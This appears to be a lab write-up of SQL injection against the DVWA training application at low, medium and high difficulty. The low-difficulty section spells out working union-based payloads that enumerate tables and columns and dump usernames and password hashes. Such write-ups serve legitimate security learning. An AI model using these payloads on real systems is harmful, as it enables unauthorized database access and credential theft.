# SQL Injection 

SQL is a standard language for querying and managing data in relational databases.It lets people ask for data and manage records stored in tables, without having to specify every step the database must take.

## Low Difficulty

In order to check if the input box is vulnerable for SQL Injection we will input a query if it shows error,if it does it is vulnerable.
enter 1'

<img width="1909" height="124" alt="Screenshot_2026-12-09-090846" src="https://github.com/user-attachments/assets/cac11f69-3a5c-4638-a07c-4115e0725029" />

it  showed us an error msg which means the input is being directly taken as query.

 now lets find the column by "1' order by 2#" command 

<img width="854" height="247" alt="Screenshot_2026-12-09-091026" src="https://github.com/user-attachments/assets/b8c1dc57-1c0c-4b5b-885e-f8690dffdede" />

It executed means there are 2 column

running "1' union select user(),database()#"

<img width="854" height="316" alt="Screenshot_2026-12-09-092336" src="https://github.com/user-attachments/assets/9a7e51ce-161f-4a20-8e91-e0630ffdb178" />

this gives the database name and username

0' union select 1,group_concat(table_name) from information_schema.tables where table_schema='dvwa'#
this will give us table name

<img width="1098" height="243" alt="Screenshot_2026-12-09-092356" src="https://github.com/user-attachments/assets/000c0cae-1ef4-4299-9de7-eee37759aeff" />

0' union select 1,group_concat(column_name) from information_schema.columns where table_schema='dvwa' and table_name='users'#
this will tell us the columns

<img width="1309" height="243" alt="Screenshot_2026-12-09-092419" src="https://github.com/user-attachments/assets/e5f3ecf6-2931-418b-b74f-1f84e70012f5" />

0' union select user,password from dvwa.users limit 0,1#
will give us the username and hash encrypted password

<img width="846" height="227" alt="Screenshot_2026-12-09-092435" src="https://github.com/user-attachments/assets/67e162e9-416e-42f4-a656-5da84f793397" />

or we can simply run
1' union select user, password from users#
this will give out all the user names and hashed passwords.

<img width="846" height="597" alt="Screenshot_2026-12-09-093249" src="https://github.com/user-attachments/assets/a0bedc4a-32d6-4d19-ad34-d70faf980704" />


## Medium Difficulty

This level do not has a input box,just option to select user id.

<img width="846" height="162" alt="Screenshot_2026-12-09-093458" src="https://github.com/user-attachments/assets/3666db73-79a8-4ac4-b022-5bb2535328f3" />

we will user burp suite to manually input the query before forwarding it.

<img width="1920" height="1027" alt="Screenshot_2026-12-09-094618" src="https://github.com/user-attachments/assets/fa2b6a4c-874a-488b-b40d-bc55cc747738" />

and we will get the data.

## High Difficulty

This  page is redirecting us to another page and then executing the command.lets enter our input in the redirected page.

<img width="1920" height="1027" alt="Screenshot_2026-12-09-094934" src="https://github.com/user-attachments/assets/744dfae9-1ed3-4b83-ad37-07bd92c29e49" />

It worked!!!













